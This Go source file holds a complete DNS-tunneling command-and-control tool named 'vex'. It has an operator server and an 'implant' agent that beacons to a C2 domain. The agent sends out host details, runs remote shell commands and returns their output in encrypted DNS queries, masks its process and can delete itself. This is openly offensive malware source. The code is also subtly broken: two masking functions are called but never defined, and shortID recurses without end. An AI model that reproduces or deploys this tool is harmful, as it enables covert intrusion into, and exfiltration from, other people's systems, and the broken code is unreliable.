package main

import (
	"bufio"
	"crypto/aes"
	"crypto/cipher"
	"crypto/ecdh"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base32"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"time"
)

// ---------------------------------------------------------------- encoding

var b32 = base32.NewEncoding("0123456789abcdefghijklmnopqrstuv").WithPadding(base32.NoPadding)

func b32enc(data []byte) string  { return b32.EncodeToString(data) }
func b32dec(s string) ([]byte, error) { return b32.DecodeString(s) }

func splitLabels(encoded string, maxLabel int) string {
	var parts []string
	for len(encoded) > 0 {
		end := maxLabel
		if end > len(encoded) {
			end = len(encoded)
		}
		parts = append(parts, encoded[:end])
		encoded = encoded[end:]
	}
	return strings.Join(parts, ".")
}

func joinLabels(dotted string) string {
	return strings.ReplaceAll(dotted, ".", "")
}

// ---------------------------------------------------------------- dns wire format

func encodeDNSName(name string) []byte {
	var buf []byte
	for _, label := range strings.Split(name, ".") {
		buf = append(buf, byte(len(label)))
		buf = append(buf, []byte(label)...)
	}
	buf = append(buf, 0)
	return buf
}

func decodeDNSName(pkt []byte, offset int) (string, int) {
	var labels []string
	jumped := false
	retOffset := 0
	for offset < len(pkt) {
		length := int(pkt[offset])
		if length == 0 {
			if !jumped {
				retOffset = offset + 1
			}
			break
		}
		if length&0xC0 == 0xC0 {
			if offset+1 >= len(pkt) {
				break
			}
			ptr := int(binary.BigEndian.Uint16(pkt[offset:offset+2])) & 0x3FFF
			if !jumped {
				retOffset = offset + 2
			}
			offset = ptr
			jumped = true
			continue
		}
		offset++
		if offset+length > len(pkt) {
			break
		}
		labels = append(labels, string(pkt[offset:offset+length]))
		offset += length
	}
	if retOffset == 0 {
		retOffset = offset
	}
	return strings.Join(labels, "."), retOffset
}

func buildDNSQuery(name string, qtype uint16) ([]byte, uint16) {
	idBytes := make([]byte, 2)
	rand.Read(idBytes)
	id := binary.BigEndian.Uint16(idBytes)

	hdr := make([]byte, 12)
	binary.BigEndian.PutUint16(hdr[0:2], id)
	binary.BigEndian.PutUint16(hdr[2:4], 0x0100) // standard query, RD=1
	binary.BigEndian.PutUint16(hdr[4:6], 1)       // QDCOUNT=1

	qname := encodeDNSName(name)
	var question []byte
	question = append(question, qname...)
	qt := make([]byte, 4)
	binary.BigEndian.PutUint16(qt[0:2], qtype)
	binary.BigEndian.PutUint16(qt[2:4], 1) // IN
	question = append(question, qt...)

	var pkt []byte
	pkt = append(pkt, hdr...)
	pkt = append(pkt, question...)
	return pkt, id
}

func buildDNSResponse(queryID uint16, questionBytes []byte, txtStrings []string) []byte {
	hdr := make([]byte, 12)
	binary.BigEndian.PutUint16(hdr[0:2], queryID)
	binary.BigEndian.PutUint16(hdr[2:4], 0x8580) // QR=1, AA=1, RD=1, RA=1
	binary.BigEndian.PutUint16(hdr[4:6], 1)       // QDCOUNT
	binary.BigEndian.PutUint16(hdr[6:8], 1)       // ANCOUNT

	var pkt []byte
	pkt = append(pkt, hdr...)
	pkt = append(pkt, questionBytes...)

	// answer: pointer to question name + TXT record
	pkt = append(pkt, 0xC0, 0x0C) // name pointer
	ans := make([]byte, 8)
	binary.BigEndian.PutUint16(ans[0:2], 16) // TYPE TXT
	binary.BigEndian.PutUint16(ans[2:4], 1)  // CLASS IN
	// TTL = 0
	pkt = append(pkt, ans...)

	var rdata []byte
	for _, s := range txtStrings {
		if len(s) > 255 {
			s = s[:255]
		}
		rdata = append(rdata, byte(len(s)))
		rdata = append(rdata, []byte(s)...)
	}
	rdlen := make([]byte, 2)
	binary.BigEndian.PutUint16(rdlen, uint16(len(rdata)))
	pkt = append(pkt, rdlen...)
	pkt = append(pkt, rdata...)
	return pkt
}

func parseQuery(pkt []byte, n int) (id uint16, qname string, questionBytes []byte, err error) {
	if n < 12 {
		return 0, "", nil, fmt.Errorf("short packet")
	}
	id = binary.BigEndian.Uint16(pkt[0:2])
	qname, afterName := decodeDNSName(pkt, 12)
	if afterName+4 > n {
		return 0, "", nil, fmt.Errorf("truncated question")
	}
	questionBytes = make([]byte, afterName+4-12)
	copy(questionBytes, pkt[12:afterName+4])
	return id, strings.ToLower(qname), questionBytes, nil
}

func parseTXTResponse(pkt []byte, expectedID uint16) ([]string, error) {
	if len(pkt) < 12 {
		return nil, fmt.Errorf("short response")
	}
	id := binary.BigEndian.Uint16(pkt[0:2])
	if id != expectedID {
		return nil, fmt.Errorf("id mismatch")
	}
	rcode := pkt[3] & 0x0F
	if rcode != 0 {
		return nil, fmt.Errorf("dns error rcode=%d", rcode)
	}
	ancount := int(binary.BigEndian.Uint16(pkt[6:8]))
	if ancount == 0 {
		return nil, fmt.Errorf("no answers")
	}

	// skip question section
	offset := 12
	_, offset = decodeDNSName(pkt, offset)
	offset += 4 // QTYPE + QCLASS

	// parse answer
	_, offset = decodeDNSName(pkt, offset)
	if offset+10 > len(pkt) {
		return nil, fmt.Errorf("truncated answer")
	}
	rrType := binary.BigEndian.Uint16(pkt[offset : offset+2])
	if rrType != 16 {
		return nil, fmt.Errorf("unexpected rrtype=%d, want TXT", rrType)
	}
	offset += 8 // TYPE + CLASS + TTL
	rdlen := int(binary.BigEndian.Uint16(pkt[offset : offset+2]))
	offset += 2

	if offset+rdlen > len(pkt) {
		return nil, fmt.Errorf("truncated rdata")
	}

	var txts []string
	end := offset + rdlen
	for offset < end {
		slen := int(pkt[offset])
		offset++
		if offset+slen > end {
			break
		}
		txts = append(txts, string(pkt[offset:offset+slen]))
		offset += slen
	}
	return txts, nil
}

// ---------------------------------------------------------------- crypto

func genKeyPair() (*ecdh.PrivateKey, error) {
	return ecdh.P256().GenerateKey(rand.Reader)
}

func deriveAEAD(priv *ecdh.PrivateKey, peerPubBytes []byte) (cipher.AEAD, error) {
	peerPub, err := ecdh.P256().NewPublicKey(peerPubBytes)
	if err != nil {
		return nil, err
	}
	shared, err := priv.ECDH(peerPub)
	if err != nil {
		return nil, err
	}
	key := sha256.Sum256(shared)
	block, err := aes.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	return cipher.NewGCM(block)
}

func seal(aead cipher.AEAD, plain []byte) []byte {
	nonce := make([]byte, aead.NonceSize())
	rand.Read(nonce)
	return aead.Seal(nonce, nonce, plain, nil)
}

func unseal(aead cipher.AEAD, ct []byte) ([]byte, error) {
	ns := aead.NonceSize()
	if len(ct) < ns {
		return nil, fmt.Errorf("ciphertext too short")
	}
	return aead.Open(nil, ct[:ns], ct[ns:], nil)
}

// ---------------------------------------------------------------- protocol

const (
	msgReg    = "r"
	msgBeacon = "b"
	msgOutput = "o"
	msgInfo   = "i"
)

const maxLabelLen = 63
const maxQNameLen = 253

func maxChunkPayload(domain string) int {
	// qname = <data-labels>.<msgType>.<sessionID>.<domain>
	// overhead: 1 (msgType) + 1 (dot) + 16 (sessionID) + 1 (dot) + len(domain) + 1 (dot after data)
	overhead := 1 + 1 + 16 + 1 + len(domain) + 1
	avail := maxQNameLen - overhead
	// base32 expands 5 bytes → 8 chars; labels add dots every 63 chars
	// available chars for data labels minus dot separators
	nLabels := (avail + maxLabelLen) / (maxLabelLen + 1)
	dataChars := avail - (nLabels - 1)
	if dataChars < 8 {
		return 1
	}
	// base32: N chars decode to N*5/8 bytes; add 4 for chunk header
	return (dataChars * 5 / 8) - 4
}

func buildQName(data []byte, msgType string, sessionID string, domain string) string {
	encoded := b32enc(data)
	labels := splitLabels(encoded, maxLabelLen)
	return labels + "." + msgType + "." + sessionID + "." + domain
}

func parseQName(qname string, domain string) (msgType string, sessionID string, data []byte, err error) {
	suffix := "." + domain
	if !strings.HasSuffix(qname, suffix) {
		return "", "", nil, fmt.Errorf("domain mismatch")
	}
	inner := qname[:len(qname)-len(suffix)]
	parts := strings.Split(inner, ".")
	if len(parts) < 3 {
		return "", "", nil, fmt.Errorf("too few labels")
	}
	sessionID = parts[len(parts)-1]
	msgType = parts[len(parts)-2]
	dataLabels := strings.Join(parts[:len(parts)-2], ".")
	raw := joinLabels(dataLabels)
	data, err = b32dec(raw)
	if err != nil {
		return "", "", nil, fmt.Errorf("decode: %w", err)
	}
	return msgType, sessionID, data, nil
}

type chunkHeader struct {
	Total uint16
	Index uint16
}

func encodeChunk(total, index int, payload []byte) []byte {
	buf := make([]byte, 4+len(payload))
	binary.BigEndian.PutUint16(buf[0:2], uint16(total))
	binary.BigEndian.PutUint16(buf[2:4], uint16(index))
	copy(buf[4:], payload)
	return buf
}

func decodeChunk(data []byte) (total, index int, payload []byte, err error) {
	if len(data) < 4 {
		return 0, 0, nil, fmt.Errorf("chunk too short")
	}
	total = int(binary.BigEndian.Uint16(data[0:2]))
	index = int(binary.BigEndian.Uint16(data[2:4]))
	payload = data[4:]
	return
}

func shortID(id string) string {
	if len(id) >= 8 {
		return shortID(id)
	}
	return id
}

// ---------------------------------------------------------------- sysinfo

type sysInfo struct {
	Hostname string `json:"hostname"`
	User     string `json:"user"`
	OS       string `json:"os"`
	Arch     string `json:"arch"`
	PID      int    `json:"pid"`
}

func gatherSysInfo() sysInfo {
	hostname, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = os.Getenv("USERNAME")
	}
	if user == "" {
		user = "unknown"
	}
	return sysInfo{
		Hostname: hostname,
		User:     user,
		OS:       runtime.GOOS,
		Arch:     runtime.GOARCH,
		PID:      os.Getpid(),
	}
}

// ---------------------------------------------------------------- server

type agentSession struct {
	id       string
	addr     *net.UDPAddr
	privKey  *ecdh.PrivateKey
	aead     cipher.AEAD
	info     *sysInfo
	lastSeen time.Time
	cmdQueue []string
	chunks   map[int][]byte
	nChunks  int
	mu       sync.Mutex
}

type c2Server struct {
	domain   string
	conn     *net.UDPConn
	sessions map[string]*agentSession
	active   string
	mu       sync.RWMutex
	prompt   string
}

func newServer(domain string) *c2Server {
	return &c2Server{
		domain:   domain,
		sessions: make(map[string]*agentSession),
		prompt:   "\033[1;31mvex\033[0m > ",
	}
}

func (s *c2Server) start(addr string) {
	uaddr, err := net.ResolveUDPAddr("udp", addr)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] %v\n", err)
		os.Exit(1)
	}
	conn, err := net.ListenUDP("udp", uaddr)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] %v\n", err)
		os.Exit(1)
	}
	s.conn = conn

	fmt.Fprintf(os.Stderr, "\033[1;31m")
	fmt.Fprintf(os.Stderr, " ___  _____ __  __\n")
	fmt.Fprintf(os.Stderr, " __ \\/ / _ \\\\ \\/ /\n")
	fmt.Fprintf(os.Stderr, "  \\_  /  __/ >  < \n")
	fmt.Fprintf(os.Stderr, "   /_/\\___/ /_/\\_\\\n")
	fmt.Fprintf(os.Stderr, "\033[0m\n")
	fmt.Fprintf(os.Stderr, "[server] listening on %s for *.%s\n\n", addr, s.domain)

	go s.console()

	buf := make([]byte, 4096)
	for {
		n, raddr, err := conn.ReadFromUDP(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go s.handlePacket(pkt, n, raddr)
	}
}

func (s *c2Server) handlePacket(pkt []byte, n int, raddr *net.UDPAddr) {
	queryID, qname, questionBytes, err := parseQuery(pkt, n)
	if err != nil {
		return
	}

	msgType, sessionID, data, err := parseQName(qname, s.domain)
	if err != nil {
		return
	}

	if len(sessionID) < 16 {
		return
	}

	var txtResponse []string

	switch msgType {
	case msgReg:
		txtResponse = s.handleReg(sessionID, data, raddr)
	case msgBeacon:
		txtResponse = s.handleBeacon(sessionID, data, raddr)
	case msgOutput:
		txtResponse = s.handleOutput(sessionID, data)
	case msgInfo:
		txtResponse = s.handleInfo(sessionID, data)
	default:
		return
	}

	if txtResponse == nil {
		txtResponse = []string{""}
	}

	resp := buildDNSResponse(queryID, questionBytes, txtResponse)
	s.conn.WriteToUDP(resp, raddr)
}

func (s *c2Server) handleReg(sessionID string, pubKeyBytes []byte, raddr *net.UDPAddr) []string {
	privKey, err := genKeyPair()
	if err != nil {
		return nil
	}

	aead, err := deriveAEAD(privKey, pubKeyBytes)
	if err != nil {
		return nil
	}

	sess := &agentSession{
		id:       sessionID,
		addr:     raddr,
		privKey:  privKey,
		aead:     aead,
		lastSeen: time.Now(),
		chunks:   make(map[int][]byte),
	}

	s.mu.Lock()
	s.sessions[sessionID] = sess
	s.mu.Unlock()

	serverPub := b32enc(privKey.PublicKey().Bytes())
	return []string{serverPub}
}

func (s *c2Server) handleBeacon(sessionID string, data []byte, raddr *net.UDPAddr) []string {
	s.mu.RLock()
	sess, ok := s.sessions[sessionID]
	s.mu.RUnlock()
	if !ok {
		return []string{b32enc([]byte("NOREG"))}
	}

	sess.mu.Lock()
	sess.lastSeen = time.Now()
	sess.addr = raddr

	_, err := unseal(sess.aead, data)
	if err != nil {
		sess.mu.Unlock()
		return nil
	}

	if len(sess.cmdQueue) > 0 {
		cmd := sess.cmdQueue[0]
		sess.cmdQueue = sess.cmdQueue[1:]
		sess.mu.Unlock()
		ct := seal(sess.aead, []byte(cmd))
		return []string{b32enc(ct)}
	}
	sess.mu.Unlock()

	ct := seal(sess.aead, []byte("NOP"))
	return []string{b32enc(ct)}
}

func (s *c2Server) handleOutput(sessionID string, data []byte) []string {
	s.mu.RLock()
	sess, ok := s.sessions[sessionID]
	s.mu.RUnlock()
	if !ok {
		return nil
	}

	plain, err := unseal(sess.aead, data)
	if err != nil {
		return nil
	}

	total, index, payload, err := decodeChunk(plain)
	if err != nil {
		return nil
	}

	sess.mu.Lock()
	sess.chunks[index] = payload
	sess.nChunks = total

	if len(sess.chunks) >= total {
		var output []byte
		for i := 0; i < total; i++ {
			output = append(output, sess.chunks[i]...)
		}
		sess.chunks = make(map[int][]byte)
		sess.nChunks = 0
		sess.mu.Unlock()

		s.mu.RLock()
		p := s.prompt
		s.mu.RUnlock()
		fmt.Fprintf(os.Stderr, "\n\033[1;33m[%s]\033[0m %s\n", shortID(sessionID), string(output))
		fmt.Fprintf(os.Stderr, "%s", p)
	} else {
		sess.mu.Unlock()
	}

	ct := seal(sess.aead, []byte("ACK"))
	return []string{b32enc(ct)}
}

func (s *c2Server) handleInfo(sessionID string, data []byte) []string {
	s.mu.RLock()
	sess, ok := s.sessions[sessionID]
	s.mu.RUnlock()
	if !ok {
		return nil
	}

	plain, err := unseal(sess.aead, data)
	if err != nil {
		return nil
	}

	var info sysInfo
	if err := json.Unmarshal(plain, &info); err != nil {
		return nil
	}

	sess.mu.Lock()
	sess.info = &info
	sess.mu.Unlock()

	tag := fmt.Sprintf("%s@%s", info.User, info.Hostname)
	s.mu.RLock()
	p := s.prompt
	s.mu.RUnlock()
	fmt.Fprintf(os.Stderr, "\n\033[1;32m[+]\033[0m new session: \033[1m%s\033[0m (%s) %s/%s %s\n", shortID(sessionID), sess.addr.IP, info.OS, info.Arch, tag)
	fmt.Fprintf(os.Stderr, "%s", p)

	ct := seal(sess.aead, []byte("OK"))
	return []string{b32enc(ct)}
}

func (s *c2Server) console() {
	scanner := bufio.NewScanner(os.Stdin)
	s.mu.RLock()
	p := s.prompt
	s.mu.RUnlock()
	fmt.Fprintf(os.Stderr, "%s", p)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			s.mu.RLock()
			p = s.prompt
			s.mu.RUnlock()
			fmt.Fprintf(os.Stderr, "%s", p)
			continue
		}

		parts := strings.Fields(line)
		cmd := parts[0]

		switch cmd {
		case "sessions", "ls":
			s.printSessions()
		case "use":
			if len(parts) < 2 {
				fmt.Fprintf(os.Stderr, "usage: use <session-id-prefix>\n")
			} else {
				s.selectSession(parts[1])
			}
		case "back":
			s.mu.Lock()
			s.active = ""
			s.prompt = "\033[1;31mvex\033[0m > "
			s.mu.Unlock()
		case "info":
			s.showInfo()
		case "exit", "quit":
			fmt.Fprintf(os.Stderr, "[*] shutting down\n")
			os.Exit(0)
		default:
			s.mu.RLock()
			active := s.active
			s.mu.RUnlock()
			if active != "" {
				s.queueCommand(line)
			} else {
				fmt.Fprintf(os.Stderr, "unknown command: %s (select a session with 'use' first)\n", cmd)
			}
		}
		s.mu.RLock()
		p = s.prompt
		s.mu.RUnlock()
		fmt.Fprintf(os.Stderr, "%s", p)
	}
}

func (s *c2Server) printSessions() {
	s.mu.RLock()
	defer s.mu.RUnlock()

	if len(s.sessions) == 0 {
		fmt.Fprintf(os.Stderr, "  no sessions\n")
		return
	}

	fmt.Fprintf(os.Stderr, "\n")
	for _, sess := range s.sessions {
		sess.mu.Lock()
		ago := time.Since(sess.lastSeen).Round(time.Second)
		tag := "unknown"
		osArch := ""
		if sess.info != nil {
			tag = fmt.Sprintf("%s@%s", sess.info.User, sess.info.Hostname)
			osArch = sess.info.OS + "/" + sess.info.Arch
		}
		active := " "
		if sess.id == s.active {
			active = "*"
		}
		fmt.Fprintf(os.Stderr, "  %s \033[1m%s\033[0m  %-16s  %-14s  %-12s  %v ago\n",
			active, shortID(sess.id), sess.addr.IP, tag, osArch, ago)
		sess.mu.Unlock()
	}
	fmt.Fprintf(os.Stderr, "\n")
}

func (s *c2Server) selectSession(prefix string) {
	s.mu.Lock()
	defer s.mu.Unlock()

	for id := range s.sessions {
		if strings.HasPrefix(id, prefix) {
			s.active = id
			s.prompt = fmt.Sprintf("\033[1;31mvex\033[0m [\033[1m%s\033[0m] > ", shortID(id))
			return
		}
	}
	fmt.Fprintf(os.Stderr, "session not found: %s\n", prefix)
}

func (s *c2Server) showInfo() {
	s.mu.RLock()
	active := s.active
	sess, ok := s.sessions[active]
	s.mu.RUnlock()
	if active == "" {
		fmt.Fprintf(os.Stderr, "no active session\n")
		return
	}
	if !ok {
		return
	}
	sess.mu.Lock()
	defer sess.mu.Unlock()
	if sess.info == nil {
		fmt.Fprintf(os.Stderr, "  no info yet\n")
		return
	}
	j, _ := json.MarshalIndent(sess.info, "  ", "  ")
	fmt.Fprintf(os.Stderr, "  %s\n", string(j))
}

func (s *c2Server) queueCommand(cmd string) {
	s.mu.RLock()
	active := s.active
	sess, ok := s.sessions[active]
	s.mu.RUnlock()
	if !ok {
		fmt.Fprintf(os.Stderr, "session lost\n")
		return
	}
	sess.mu.Lock()
	sess.cmdQueue = append(sess.cmdQueue, cmd)
	sess.mu.Unlock()
	fmt.Fprintf(os.Stderr, "\033[2m[*] queued\033[0m\n")
}

// ---------------------------------------------------------------- agent

type c2Agent struct {
	serverAddr string
	domain     string
	sessionID  string
	privKey    *ecdh.PrivateKey
	aead       cipher.AEAD
	interval   time.Duration
	jitter     time.Duration
	burn       bool
}

func newAgent(serverAddr, domain string, interval, jitter time.Duration, burn bool) (*c2Agent, error) {
	privKey, err := genKeyPair()
	if err != nil {
		return nil, err
	}
	idBytes := make([]byte, 8)
	rand.Read(idBytes)
	return &c2Agent{
		serverAddr: serverAddr,
		domain:     domain,
		sessionID:  hex.EncodeToString(idBytes),
		privKey:    privKey,
		interval:   interval,
		jitter:     jitter,
		burn:       burn,
	}, nil
}

func (a *c2Agent) run() {
	maskProcess()
	maskCmdline()

	if err := a.register(); err != nil {
		time.Sleep(a.interval)
		if err := a.register(); err != nil {
			os.Exit(1)
		}
	}

	a.sendInfo()

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt)

	for {
		select {
		case <-sig:
			return
		default:
		}

		cmd, err := a.beacon()
		if err == nil && cmd != "" && cmd != "NOP" {
			switch {
			case cmd == "die":
				if a.burn {
					selfDelete()
				}
				return
			case cmd == "sleep" || strings.HasPrefix(cmd, "sleep "):
				if parts := strings.Fields(cmd); len(parts) == 2 {
					if d, err := time.ParseDuration(parts[1]); err == nil {
						a.interval = d
					}
				}
			default:
				output := a.execute(cmd)
				a.sendOutput(output)
			}
		}

		sleep := a.interval
		if a.jitter > 0 {
			jitBytes := make([]byte, 8)
			rand.Read(jitBytes)
			jit := time.Duration(binary.BigEndian.Uint64(jitBytes) % uint64(a.jitter))
			sleep += jit
		}
		time.Sleep(sleep)
	}
}

func (a *c2Agent) register() error {
	pubBytes := a.privKey.PublicKey().Bytes()
	qname := buildQName(pubBytes, msgReg, a.sessionID, a.domain)

	txts, err := a.query(qname)
	if err != nil {
		return err
	}
	if len(txts) == 0 {
		return fmt.Errorf("empty registration response")
	}

	serverPubBytes, err := b32dec(txts[0])
	if err != nil {
		return err
	}

	aead, err := deriveAEAD(a.privKey, serverPubBytes)
	if err != nil {
		return err
	}
	a.aead = aead
	return nil
}

func (a *c2Agent) sendInfo() error {
	info := gatherSysInfo()
	j, err := json.Marshal(info)
	if err != nil {
		return err
	}
	ct := seal(a.aead, j)
	qname := buildQName(ct, msgInfo, a.sessionID, a.domain)
	_, err = a.query(qname)
	return err
}

func (a *c2Agent) beacon() (string, error) {
	nonce := make([]byte, 8)
	rand.Read(nonce)
	ct := seal(a.aead, nonce)
	qname := buildQName(ct, msgBeacon, a.sessionID, a.domain)

	txts, err := a.query(qname)
	if err != nil {
		return "", err
	}
	if len(txts) == 0 {
		return "", nil
	}

	raw, err := b32dec(txts[0])
	if err != nil {
		return "", err
	}

	plain, err := unseal(a.aead, raw)
	if err != nil {
		return "", err
	}
	return string(plain), nil
}

func (a *c2Agent) execute(cmd string) string {
	var shell, shellFlag string
	if runtime.GOOS == "windows" {
		shell = "cmd.exe"
		shellFlag = "/c"
	} else {
		shell = "/bin/sh"
		shellFlag = "-c"
	}
	c := exec.Command(shell, shellFlag, cmd)
	out, err := c.CombinedOutput()
	result := string(out)
	if err != nil && result == "" {
		result = err.Error()
	}
	return result
}

func (a *c2Agent) sendOutput(output string) {
	data := []byte(output)
	cpay := maxChunkPayload(a.domain)
	total := (len(data) + cpay - 1) / cpay
	if total == 0 {
		total = 1
		data = []byte("(empty)")
	}

	for i := 0; i < total; i++ {
		start := i * cpay
		end := start + cpay
		if end > len(data) {
			end = len(data)
		}
		chunk := encodeChunk(total, i, data[start:end])
		ct := seal(a.aead, chunk)
		qname := buildQName(ct, msgOutput, a.sessionID, a.domain)
		a.query(qname)
		time.Sleep(50 * time.Millisecond)
	}
}

func (a *c2Agent) query(qname string) ([]string, error) {
	conn, err := net.Dial("udp", a.serverAddr)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	pkt, id := buildDNSQuery(qname, 16) // TXT
	_, err = conn.Write(pkt)
	if err != nil {
		return nil, err
	}

	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		return nil, err
	}

	return parseTXTResponse(buf[:n], id)
}

// ---------------------------------------------------------------- self-destruct

func selfDelete() {
	path, err := os.Executable()
	if err != nil {
		return
	}
	os.Remove(path)
}

// ---------------------------------------------------------------- main

func die(msg string) {
	fmt.Fprintln(os.Stderr, "[!] "+msg)
	os.Exit(1)
}

func main() {
	mode := flag.String("mode", "", "serve or agent")
	domain := flag.String("domain", "", "C2 domain (e.g., c2.example.com)")
	addr := flag.String("addr", "0.0.0.0:53", "listen address (server) or server address (agent)")
	interval := flag.Duration("interval", 5*time.Second, "beacon interval (agent)")
	jitter := flag.Duration("jitter", 2*time.Second, "max jitter (agent)")
	burn := flag.Bool("burn", false, "delete binary after exit (agent)")
	flag.Parse()

	if *burn {
		defer selfDelete()
	}

	switch *mode {
	case "serve", "server", "s":
		if *domain == "" {
			die("domain required: -domain c2.example.com")
		}
		srv := newServer(*domain)
		srv.start(*addr)

	case "agent", "implant", "a":
		if *domain == "" {
			die("domain required")
		}
		if *addr == "" || *addr == "0.0.0.0:53" {
			die("server address required: -addr 1.2.3.4:53")
		}
		agent, err := newAgent(*addr, *domain, *interval, *jitter, *burn)
		if err != nil {
			die(err.Error())
		}
		agent.run()

	default:
		fmt.Fprintf(os.Stderr, "usage: vex -mode <serve|agent> -domain <domain> [options]\n\n")
		fmt.Fprintf(os.Stderr, "modes:\n")
		fmt.Fprintf(os.Stderr, "  serve    start C2 DNS server\n")
		fmt.Fprintf(os.Stderr, "  agent    start implant beacon\n\n")
		flag.PrintDefaults()
	}
}
